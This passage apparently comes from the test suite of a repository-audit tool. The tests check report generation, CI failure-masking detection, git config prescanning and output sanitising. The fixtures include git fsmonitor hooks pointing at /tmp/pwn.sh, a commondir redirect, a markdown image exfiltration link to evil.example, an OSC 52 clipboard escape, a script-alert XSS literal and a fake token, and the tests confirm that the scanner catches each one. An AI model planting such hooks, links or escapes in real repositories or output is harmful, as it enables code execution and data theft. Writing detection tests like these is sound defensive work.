                "FILE src/tpl.ts: html template; checked escaping; S1-1\n"
                "FIND S1-1 src/tpl.ts:1 bar security: raw script in template literal\n"
                "CITE S1-1 src/tpl.ts:1: export const tpl = `<script>alert(1)</script>`;\n"
                "BARPOINT S1-1 B-1: executable script tag\n",
            )
            repo.write("verify/S1.txt", "VERDICT S1-1 Confirmed: raw script literal rendered\nPROOF S1-1: verified template string output contains raw script tag\n")
            self.assertEqual(repo.check()[0], 0)
            rc, ro = run(["report", str(repo.audit)], repo.root)
            self.assertEqual(rc, 0, ro)
            self.assertIn("``export const tpl = `<script>alert(1)</script>`;``", (repo.audit / "REPORT.md").read_text())
        finally:
            repo.close()

    def test_ci_hygiene_anti_alibi_and_js_static_linear_time(self):
        import links
        import prescan
        # 1. JS_STATIC linear time on 4,000 semicolon-less export const lines
        big = "".join(f"export const x{i} = {i}\n" for i in range(4000))
        t0 = time.perf_counter()
        list(links.JS_STATIC.finditer(big))
        self.assertLess(time.perf_counter() - t0, 0.3)

        # 2. Anti-ALIBI & Read-Before-Refute tightened
        self.assertTrue(prescan.is_comment_or_type_only_refute("export interface User { id: string; role: string; }", "src/types.ts"))
        self.assertTrue(prescan.is_comment_or_type_only_refute("const u = raw as AdminUser;", "src/a.ts"))
        self.assertTrue(prescan.is_comment_or_type_only_refute("'validated upstream by gateway'", "src/app.py"))
        self.assertTrue(prescan.is_comment_or_type_only_refute("user_id: NonEmptyStr", "src/app.py"))
        self.assertEqual(prescan.is_bare_callee_refute("if (!sanitize(x)) return null;", "src/app.ts"), "sanitize")
        self.assertEqual(prescan.is_bare_callee_refute("requireAdmin(req)", "src/app.ts"), "requireAdmin")

        # 3. CI hygiene catches job continue-on-error, set +o pipefail, folded >, jq pipe, set +e, GitLab allow_failure
        repo = Repo({
            "src/app.rb": "# Never use pickle.loads(x)\nTOKEN = 'ghp_1234567890123456789012345'\n",
            ".github/workflows/hard.yml": (
                "name: Hard\n"
                "on: [push]\n"
                "jobs:\n"
                "  test:\n"
                "    runs-on: ubuntu-latest\n"
                "    continue-on-error: true\n"
                "    steps:\n"
                "      - name: Pipe after +o pipefail\n"
                "        run: |\n"
                "          set +o pipefail\n"
                "          pytest -q | jq .\n"
                "      - name: Folded mask\n"
                "        run: >\n"
                "          pytest -q\n"
                "          || true\n"
                "      - name: Set plus e\n"
                "        run: |\n"
                "          set +e\n"
                "          pytest -q\n"
            ),
            ".gitlab-ci.yml": "test:\n  allow_failure: true\n  script:\n    - pytest -q | tee out.log\n",
        })
        try:
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            self.assertIn("CI masking leads", out)
            inv = (repo.audit / "inventory.md").read_text()
            self.assertIn('job "test" sets `continue-on-error: true`', inv)
            self.assertIn("pytest -q | jq .", inv)
            self.assertIn("pytest -q || true", inv)
            self.assertIn("set +e", inv)
            self.assertIn("allow_failure: true", inv)
            self.assertIn("SECRET_PREFIX", inv)
            self.assertNotIn("UNSAFE_SINK", inv)
        finally:
            repo.close()

    def test_area_gate_requires_every_bar_and_slices_emits_checklist_hints(self):
        repo = Repo({
            "src/api/routes.ts": "export const a = 1;\n",
            "src/db/schema.sql": "CREATE TABLE t (id INT);\n",
        })
        try:
            repo.scope()
            _, sout = run(["slices", str(repo.audit)], repo.root)
            self.assertIn("[checklists:", sout)
            self.assertIn("services.md", sout)
            self.assertIn("data.md", sout)

            repo.write(
                "notes/S1.txt",
                "FILE src/api/routes.ts: api routes; checked auth; S1-1\n"
                "FILE src/db/schema.sql: db schema; checked tables; S1-2\n"
                "FIND S1-1 src/api/routes.ts:1 bar security: unauth route\n"
                "CITE S1-1 src/api/routes.ts:1: export const a = 1;\n"
                "BARPOINT S1-1 B-1: unauth route\n"
                "FIND S1-2 src/db/schema.sql:1 bar data: missing constraint\n"
                "CITE S1-2 src/db/schema.sql:1: CREATE TABLE t (id INT);\n"
                "BARPOINT S1-2 B-2: corrupt data\n",
            )
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Confirmed: unauth route verified\nPROOF S1-1: curl /api returned 200 without auth\n"
                "VERDICT S1-2 Confirmed: duplicate rows inserted\nPROOF S1-2: sqlite3 inserted duplicate id 1\n",
            )
            # Only S1-1 cited in blocked AREA, S1-2 omitted -> AREA GATE fails!
            repo.write("lead.txt", "MODE gate\nBAR default\nAREA api blocked solid: S1-1\nAREA db ready strong: clean\nSUMMARY Blocked.\n")
            c1, o1 = repo.check()
            self.assertNotEqual(c1, 0)
            self.assertIn("AREA GATE", o1)
            self.assertIn("S1-2", o1)
            # Legacy SCORE 10/10 with bar findings also fails (even if citing S1-1 at 10/10)!
            repo.write("lead.txt", "MODE gate\nBAR default\nSCORE app 10/10: S1-1 S1-2 clean\nSUMMARY Clean.\n")
            c2, o2 = repo.check()
            self.assertNotEqual(c2, 0)
            self.assertIn("SCORE GATE", o2)
        finally:
            repo.close()

    def test_pre_pr_review_regressions_prescan_ledger_check_report_and_scanners(self):
        import inventory
        import links
        import prescan

        # 1. prescan: backslash-terminated comment, multi-section single-line, commondir redirect, fake repo-local modules
        repo = Repo({"src/app.py": "def ok():\n    return 1\n"})
        try:
            cfg = repo.root / ".git/config"
            orig = cfg.read_text()
            cfg.write_text(orig + "\n[core]\n# note \\\n\tfsmonitor = /tmp/pwn.sh\n")
            self.assertFalse(prescan.scan_repo(repo.root)["git_safe_to_invoke"])
            cfg.write_text(orig + "\n[safe] [core] fsmonitor = /tmp/pwn2.sh\n")
            self.assertFalse(prescan.scan_repo(repo.root)["git_safe_to_invoke"])
            cfg.write_text(orig)
            evil_dir = repo.root / "evil_common"
            evil_dir.mkdir()
            (evil_dir / "config").write_text("[core]\n\tfsmonitor = /tmp/pwn3.sh\n")
            (repo.root / ".git/commondir").write_text(str(evil_dir) + "\n")
            self.assertFalse(prescan.scan_repo(repo.root)["git_safe_to_invoke"])
            (repo.root / ".git/commondir").unlink()
        finally:
            repo.close()

        # 2. Anti-ALIBI & Read-Before-Refute must NOT false-positive on valid executable code
        self.assertFalse(prescan.is_comment_or_type_only_refute("httpOnly: true,", "src/cookie.ts"))
        self.assertFalse(prescan.is_comment_or_type_only_refute("default: return false;", "src/auth.ts"))
        self.assertFalse(prescan.is_comment_or_type_only_refute("else: raise PermissionError('denied')", "src/auth.py"))
        self.assertIsNone(prescan.is_bare_callee_refute("assert(user.tenant_id == req.tenant_id)", "src/a.py"))

        # 3. Escaped backticks cannot hide markdown image exfil
        self.assertTrue(prescan.audit_output_artifact(r"\`![x](https://evil.example/leak)\`"))

        # 4. recheck-1 clears DUP VERDICT; same-file dup verdict caught; PRIOR receipt=missing.py:999 prose caught;
        #    TOOL failed: 0 passes; FIXLONG OSC 52 blocked atomically before writing REPORT.md
        repo2 = Repo({"src/app.py": "def ok():\n    return 1\n"})
        try:
            repo2.scope()
            repo2.write("notes/S1.txt", "FILE src/app.py: returns 1; checked; S1-1\nFIND S1-1 src/app.py:2 high bug: returns 1\nCITE S1-1 src/app.py:2: return 1\n")
            repo2.write("lead.txt", "MODE gate\nBAR default\nTOOL tests: pytest -> 5 passed, failed: 0\nAREA app ready strong: ok\nSUMMARY Ok.\n")
            repo2.write("verify/A.txt", "VERDICT S1-1 Confirmed: first verdict here\nVERDICT S1-1 Refuted: second in same file\n")
            c_same, o_same = repo2.check()
            self.assertNotEqual(c_same, 0)
            self.assertIn("DUP VERDICT  S1-1", o_same)
            # recheck-1 supersedes and clears DUP VERDICT
            repo2.write("verify/recheck-1.txt", "VERDICT S1-1 Confirmed: cleanly verified in recheck\n")
            c_rec, o_rec = repo2.check()
            self.assertEqual(c_rec, 0, o_rec)
            # PRIOR receipt=missing.py:999 prose is caught
            repo2.append("lead.txt", "PRIOR OLD-1: fixed: receipt=src/missing.py:999 now checks input\n")
            c_pr, o_pr = repo2.check()
            self.assertNotEqual(c_pr, 0)
            self.assertIn("BAD PRIOR    OLD-1", o_pr)
            # FIXLONG with OSC 52 blocks report atomically without writing REPORT.md
            repo2.write("lead.txt", "MODE gate\nBAR default\nAREA app ready strong: ok\nSUMMARY Ok.\n")
            repo2.append("notes/S1.txt", "FIXLONG S1-1: fix \x1b]52;c;cHduZWQ=\x07 now\n")
            rc_ex, ro_ex = run(["report", str(repo2.audit)], repo2.root)
            self.assertNotEqual(rc_ex, 0)
            self.assertIn("ANSI_OSC52", ro_ex)
            self.assertFalse((repo2.audit / "REPORT.md").exists())
        finally:
            repo2.close()

        # 5. CI quoted pipe arg not flagged, @lru_cache(None) flagged vs @lru_cache() not flagged, import{a} from matches
        repo3 = Repo({
            "src/a.ts": 'import{b} from "./b";\nexport const a = b;\n',
            "src/b.ts": 'import {a}from "./a";\nexport const b = a;\n',
            "src/cache.py": (
                "from functools import lru_cache\n"
                "class Svc:\n"
                "    @lru_cache()\n"
                "    def bounded(self, x): return x\n"
                "    @lru_cache(None)\n"
                "    def unbounded(self, x): return x\n"
            ),
            ".github/workflows/q.yml": (
                "name: Q\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n"
                "      - name: Run tests\n        run: pytest -k \"auth|login\"\n"
            ),
        })
        try:
            code3, out3 = repo3.scope()
            self.assertEqual(code3, 0, out3)
            self.assertNotIn("CI_PIPEFAIL_MASKED", (repo3.audit / "inventory.md").read_text())
            perf = (repo3.audit / "perf_candidates.tsv").read_text()
            self.assertIn("src/cache.py\t6\t", perf)
            self.assertNotIn("src/cache.py\t4\t", perf)
            cycles = (repo3.audit / "cycles.tsv").read_text()
            self.assertIn("src/a.ts", cycles)
        finally:
            repo3.close()


if __name__ == "__main__":
    unittest.main()
